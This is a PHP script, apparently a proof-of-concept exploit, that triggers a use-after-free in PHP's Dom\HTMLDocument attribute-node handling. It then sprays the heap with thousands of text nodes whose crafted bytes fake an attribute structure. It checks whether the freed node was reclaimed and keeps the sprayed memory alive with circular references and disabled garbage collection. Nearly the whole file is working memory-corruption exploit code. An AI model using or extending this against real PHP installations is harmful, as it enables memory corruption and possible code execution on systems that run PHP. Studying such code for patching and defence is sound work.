<?php
error_reporting(0);
register_shutdown_function(function(){ exit(0); });

$dom1 = Dom\HTMLDocument::createEmpty();
$a1 = $dom1->createAttribute("my-attribute");
$c = $dom1->appendChild($dom1->createElement("container"));
$a2 = $dom1->createAttribute("my-attribute");
$a4 = $dom1->createAttributeNS("urn:a", "my-attribute");
$c->setAttributeNode($a1);
$c->setAttributeNode($a4);
@$c->setAttributeNode($a2);
@$c->setAttributeNode($a1);  // FREE a2

// Spray: type=2 (XML_ATTRIBUTE_NODE) at offset 8, name pointer at offset 16
// Use a known address pattern at offset 16 to verify spray worked
$base = str_repeat("\xCC", 95);
// type = XML_ATTRIBUTE_NODE (2)
$base[8] = "\x02"; $base[9] = "\x00"; $base[10] = "\x00"; $base[11] = "\x00";
// name = pattern 0xAAAAAAAAAAAAAAAA (will segfault when read, but we just check type first)
$base[16] = "\xAA"; $base[17] = "\xAA"; $base[18] = "\xAA"; $base[19] = "\xAA";
$base[20] = "\xAA"; $base[21] = "\xAA"; $base[22] = "\xAA"; $base[23] = "\xAA";
// ns = NULL
for ($j = 72; $j < 80; $j++) $base[$j] = "\x00";
// parent non-null
for ($j = 40; $j < 48; $j++) $base[$j] = "\x01";

$spray = [];
for ($i = 0; $i < 4000; $i++) {
    $spray[] = $dom1->createTextNode($base);
}

// Check: nodeType should be 2 (spray type)
$type = @$a2->nodeType;
echo "type=$type (expected 2)\n";

gc_disable();
$GLOBALS['_ca'] = [];
$GLOBALS['_cb'] = [&$GLOBALS['_ca']];
$GLOBALS['_ca'][] = &$GLOBALS['_cb'];
$GLOBALS['_ca'][] = $spray;
